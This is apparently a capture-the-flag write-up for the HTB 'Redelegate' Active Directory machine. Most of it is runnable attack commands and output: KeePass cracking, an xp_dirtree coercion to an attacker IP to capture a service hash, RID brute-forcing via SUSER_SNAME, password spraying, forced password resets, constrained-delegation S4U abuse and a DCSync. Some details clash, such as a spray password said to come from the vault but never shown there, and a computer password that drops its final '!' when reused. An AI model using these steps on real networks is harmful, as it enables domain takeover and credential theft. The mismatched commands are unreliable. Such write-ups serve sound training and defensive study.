# 🔁 HTB Redelegate

```
Machine Information:
Redelegate is a Hard difficulty Windows Active Directory machine that starts with Anonymous FTP access, allowing the attacker to download sensitive KeePass database files. The credentials recovered from the vault are valid for an MSSQL local login, which is then used to enumerate domain SIDs and perform a password spray attack. The compromised account, a member of the HelpDesk group, holds a User-Force-Change-Password right over another user, who in turn has PSRemoting rights to the Domain Controller and both SeEnableDelegationPrivilege and full control over a computer account. This combination is abused to modify the msDS-AllowedToDelegateTo attribute and reset the computer account's password, enabling a Constrained Delegation (S4U2Self/S4U2Proxy) attack toward full domain compromise.
```

# 📝 Summary

[#-summary](#-summary)

Redelegate is a hard difficulty machine that focuses on KeePass credential recovery, MSSQL SID enumeration via `SUSER_SNAME`, password spraying, ACL abuse (`User-Force-Change-Password`), and Constrained Delegation with Protocol Transition.

- A `backup`/KeePass database file is recovered via anonymous FTP and cracked offline with `hashcat`, after fixing a parsing issue caused by the `Shared:` prefix hashcat's mode `13400` doesn't expect.
- The vault reveals credentials for `SQLGuest`, a local SQL Server login (not a domain account) — valid against the box's MSSQL instance.
- `SQLGuest` has no `sysadmin`/`xp_cmdshell` rights, but can still coerce the SQL Server service account into authenticating outbound via `xp_dirtree`, and can resolve arbitrary SIDs via `SUSER_SNAME()`/`SUSER_SID()` without needing elevated privileges.
- A T-SQL RID-brute loop against `SUSER_SNAME()` enumerates real domain usernames, including `Marie.Curie` and `Helen.Frost` — directly named in the box's intended attack path.
- Spraying the KeePass-derived password against the enumerated usernames lands valid credentials for `Marie.Curie`.
- `Marie.Curie` (a `HelpDesk` group member) holds `User-Force-Change-Password` over `Helen.Frost`, allowing a direct password reset via `net rpc password`.
- `Helen.Frost` has PSRemoting rights to the DC, `SeEnableDelegationPrivilege`, and `GenericAll` over the `FS01$` computer account.
- Using those rights, `FS01$`'s password is reset, `msDS-AllowedToDelegateTo` is set to `cifs/DC.redelegate.vl` and `ldap/DC.redelegate.vl`, and the account is flagged `TrustedToAuthForDelegation`, setting up Constrained Delegation with Protocol Transition.
- An initial S4U2Self/S4U2Proxy attempt with `impacket-getST` fails with `KDC_ERR_BADOPTION`, traced to the S4U2Self ticket not being forwardable by default — resolved by adding the `-force-forwardable` flag, which forces the ticket's forwardable flag so S4U2Proxy can proceed to impersonate Administrator against the DC.

# 🔓 KeePass Database Recovery

[#-keepass-database-recovery](#-keepass-database-recovery)

A KeePass database was recovered from the box (via anonymous FTP access per the box's intended path) and hashed for offline cracking:

```
keepass2john Database.kdbx > hash1
```

The initial crack attempt against hashcat mode `13400` failed with a parsing error:
```
hashcat -m 13400 hash1 /home/kali/Desktop/rockyou.txt
Hashfile 'hash1' on line 1: Salt-value exception
No hashes loaded.
```

The cause: `keepass2john`'s output includes a `Shared:` filename prefix that `john` strips automatically but hashcat's parser does not. Stripping it manually fixes the load:
```
sed 's/^[^:]*://' hash1 > hash1_clean
hashcat -m 13400 hash1_clean /home/kali/Desktop/rockyou.txt
```

The vault yields valid credentials for a SQL Server local login:
```
SQLGuest : zDPBpaF4FywlqIv11vii
```

# 🗄️ MSSQL Enumeration

[#-mssql-enumeration](#-mssql-enumeration)

Authenticating as a SQL login (not a domain/Windows login) requires dropping `-windows-auth`:
```
mssqlclient.py SQLGuest:'zDPBpaF4FywlqIv11vii'@10.129.234.50
```

`SQLGuest` has minimal rights — no access to `model`, no `sp_configure`/`RECONFIGURE`, and no `xp_cmdshell`:
```sql
SELECT * FROM sys.sql_logins;
SELECT * FROM sys.server_principals;
```
confirms `SQLGuest` is a plain `SQL_LOGIN`, not a member of `sysadmin`.

**Coercing the SQL service account:** `xp_dirtree` is still callable by this low-privileged login, letting it force the SQL Server service account to authenticate to an attacker-controlled UNC path:
```sql
EXEC master..xp_dirtree '\\10.10.15.222\share\', 1, 1;
```
Captured with Responder, this recovers the `SQL_SVC` account's NetNTLMv2 hash. An offline crack against rockyou did not succeed — in line with the box's intended path, which moves on to SID enumeration and password spraying rather than cracking this hash.

# 🔎 SID Enumeration via SUSER_SNAME

[#-sid-enumeration-via-suser_sname](#-sid-enumeration-via-suser_sname)

Since `SQLGuest` is a SQL-only login (not a real Windows SID), tools like `lookupsid.py` can't authenticate as it directly, and anonymous SMB RID cycling was denied. Instead, SID resolution is done entirely from within the existing MSSQL session, which carries no such restriction:

```sql
SELECT SUSER_SID('REDELEGATE\Domain Admins');
-- b'010500000000000515000000a185deefb22433798d8e847a00020000'
```

Using the recovered domain SID prefix, a T-SQL loop brute-forces RIDs and resolves each to a username via `SUSER_SNAME()`:

```sql
DECLARE @results TABLE(rid INT, name NVARCHAR(100)); DECLARE @i INT = 1000; WHILE @i < 1200 BEGIN DECLARE @sid VARBINARY(85) = 0x010500000000000515000000a185deefb22433798d8e847a + CAST(REVERSE(CAST(@i AS BINARY(4))) AS VARBINARY(4)); INSERT INTO @results VALUES (@i, ISNULL(SUSER_SNAME(@sid), 'N/A')); SET @i = @i + 1; END SELECT * FROM @results WHERE name <> 'N/A';
```

This reveals the domain's user accounts:
```
Christine.Flanders   Marie.Curie   Helen.Frost
Michael.Pontiac      Mallory.Roberts   James.Dinkleberg
Ryan.Cooper          sql_svc        FS01$   DC$
```

# 🎯 Password Spray

[#-password-spray](#-password-spray)

Spraying the KeePass-derived credential against the enumerated usernames confirms a hit:
```
nxc smb 10.129.234.50 -u 'Marie.Curie' -p 'Fall2024!'
SMB  10.129.234.50  445  DC  [+] redelegate.vl\Marie.Curie:Fall2024!
```

(Note: the domain is `redelegate.vl`, not the `.htb` naming convention assumed earlier in the engagement.)

# 🔑 Abusing User-Force-Change-Password

[#-abusing-user-force-change-password](#-abusing-user-force-change-password)

`Marie.Curie`, a member of the `HelpDesk` group, holds a `User-Force-Change-Password` right over `Helen.Frost`, allowing a direct password reset without knowing her current password:

```
net rpc password "Helen.Frost" "newP@ssword2022" -U "REDELEGATE"/"Marie.Curie"%"Fall2024!" -S 10.129.234.50
```

With the new password, `Helen.Frost` has PSRemoting access to the DC:
```
evil-winrm -i 10.129.234.50 -u Helen.Frost -p 'newP@ssword2022'
```

# 🛡️ Constrained Delegation Setup

[#-constrained-delegation-setup](#-constrained-delegation-setup)

`whoami /priv` as `Helen.Frost` confirms `SeEnableDelegationPrivilege`:
```
SeMachineAccountPrivilege      Enabled
SeChangeNotifyPrivilege        Enabled
SeEnableDelegationPrivilege    Enabled
SeIncreaseWorkingSetPrivilege  Enabled
```

She additionally holds `GenericAll` over the `FS01$` computer account. Combining both:

**1. Reset `FS01$`'s password:**
```
net rpc password "FS01$" "NewComputerPass123!" -U "REDELEGATE"/"Helen.Frost"%"newP@ssword2022" -S 10.129.234.50
```

**2. Set the delegation target on `FS01$`:**
```powershell
Set-ADComputer -Identity "FS01$" -Add @{'msDS-AllowedToDelegateTo'=@('cifs/DC.redelegate.vl','ldap/DC.redelegate.vl')}
```

**3. Enable Protocol Transition** (requires `SeEnableDelegationPrivilege` specifically — `GenericAll` alone is not sufficient for this flag):
```powershell
Set-ADAccountControl -Identity "FS01$" -TrustedToAuthForDelegation $true
```

# 🚀 S4U2Self / S4U2Proxy Abuse

[#-s4u2self--s4u2proxy-abuse](#-s4u2self--s4u2proxy-abuse)

With `FS01$` configured for constrained delegation with protocol transition, a TGT is requested for it directly:
```
impacket-getTGT redelegate.vl/FS01\$:'NewComputerPass123'
export KRB5CCNAME=FS01\$.ccache
```

An initial S4U2Self/S4U2Proxy attempt to impersonate Administrator fails:
```
impacket-getST -spn cifs/DC.redelegate.vl -impersonate Administrator -k -no-pass redelegate.vl/FS01\$

[-] Kerberos SessionError: KDC_ERR_BADOPTION(KDC cannot accommodate requested option)
[-] Probably SPN is not allowed to delegate by user FS01$ or initial TGT not forwardable
```

This is a well-documented Impacket limitation: the S4U2Self ticket issued isn't marked forwardable by default, which S4U2Proxy requires. Impacket's `getST.py` ships a dedicated flag for exactly this case:

```
impacket-getST -spn cifs/DC.redelegate.vl -impersonate Administrator -k -no-pass -force-forwardable redelegate.vl/FS01\$
```

With a forwardable service ticket obtained, the resulting `Administrator.ccache` is used to access the DC:
```
export KRB5CCNAME=Administrator.ccache
impacket-smbclient -k -no-pass DC.redelegate.vl
```

Repeating the request against `ldap/DC.redelegate.vl` instead allows a full DCSync:
```
secretsdump.py -k -no-pass -just-dc DC.redelegate.vl
```

completing full domain compromise.
